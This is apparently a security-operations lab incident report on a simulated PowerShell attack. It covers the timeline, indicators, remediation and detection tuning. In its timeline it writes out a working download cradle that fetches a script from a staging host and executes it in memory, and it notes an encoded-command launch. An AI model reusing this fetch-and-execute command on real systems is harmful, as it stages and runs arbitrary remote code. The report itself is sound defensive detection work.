# IR-003 - Malicious PowerShell download & encoded execution

| | |
|---|---|
| **Incident ID** | IR-003 |
| **Date detected** | 2026-12-01 (lab simulation) |
| **Analyst** | &lt;your name&gt; |
| **Severity** | High |
| **Status** | Closed - simulated |
| **ATT&CK** | T1059.001 PowerShell, T1105 Ingress Tool Transfer, T1027 Obfuscation |
| **Rules** | R09 (100140), R10 (100141) |

## 1. Executive summary
The Windows endpoint ran a PowerShell download cradle that fetched a script from an external host (`10.10.10.40:8000`) and executed it in memory, followed by an encoded PowerShell command. In the lab the downloaded payload was harmless (it wrote a marker file), but the behaviour is identical to how droppers stage second-stage malware. Script Block Logging captured the de-obfuscated code and Wazuh alerted on both the cradle and the encoded command.

## 2. Timeline (UTC)
| Time | Event | Source | Rule |
|------|-------|--------|------|
| 12:30:10 | PowerShell: `IEX (New-Object Net.WebClient).DownloadString('http://10.10.10.40:8000/hello.ps1')` | PowerShell 4104 | R09 (100140) |
| 12:30:10 | Outbound connection powershell.exe -> 10.10.10.40:8000 | Sysmon 3 | (context) |
| 12:30:12 | `powershell.exe -EncodedCommand <base64>` launched | Sysmon 1 | R10 (100141) |

*Time-to-detect: seconds from execution; both rules are single-event.*

## 3. Indicators of compromise
| Type | Value | Notes |
|------|-------|-------|
| URL | http://10.10.10.40:8000/hello.ps1 | Staging server (lab Kali) |
| Behaviour | Net.WebClient.DownloadString + IEX | In-memory execution, no file on disk |
| Command | powershell -EncodedCommand (base64) | Obfuscated launch |
| Marker | C:\SOCLab\out\payload-ran-*.txt | Benign lab artifact proving execution |

## 4. Evidence
- Wazuh alerts 100140/100141 (screenshots).
- `Get-WinEvent -LogName Microsoft-Windows-PowerShell/Operational | ? Id -eq 4104` showing the full script block.
- Kali web-server log line recording the GET for hello.ps1 (from `serve-payload.sh` output).
- Start times in `testing/attack-log.csv` (test T03).

## 5. Root cause
PowerShell executed attacker-controlled code pulled from the network. Enabled by unrestricted outbound HTTP and a default PowerShell execution policy (which is not a security boundary).

## 6. Impact
In the lab, none (benign payload). The pattern would normally deliver and run arbitrary code with the user's privileges, establishing a foothold.

## 7. Containment & remediation
1. Kill the PowerShell process and isolate the host.
2. Block the staging IP/domain; pull the payload for analysis.
3. Constrain PowerShell: Constrained Language Mode, AppLocker/WDAC, and ScriptBlock logging everywhere.
4. Restrict outbound traffic from workstations through a proxy; alert on direct-to-IP HTTP.

## 8. Detection gaps / tuning
- R09 needs Script Block Logging (4104) enabled (`config/windows/enable-logging.ps1`). Without it, you only see the Sysmon process-create line and must rely on R10 / command-line heuristics.
- Legitimate admin/module installs can match R09's download pattern - the PowerShell Gallery exclusion (tuning T06) handles the common case.

## 9. Lessons learned
Script Block Logging records code *after* de-obfuscation, so `-EncodedCommand` and string tricks don't hide the intent. Enabling it before the test was the difference between a clear detection and a blind spot.
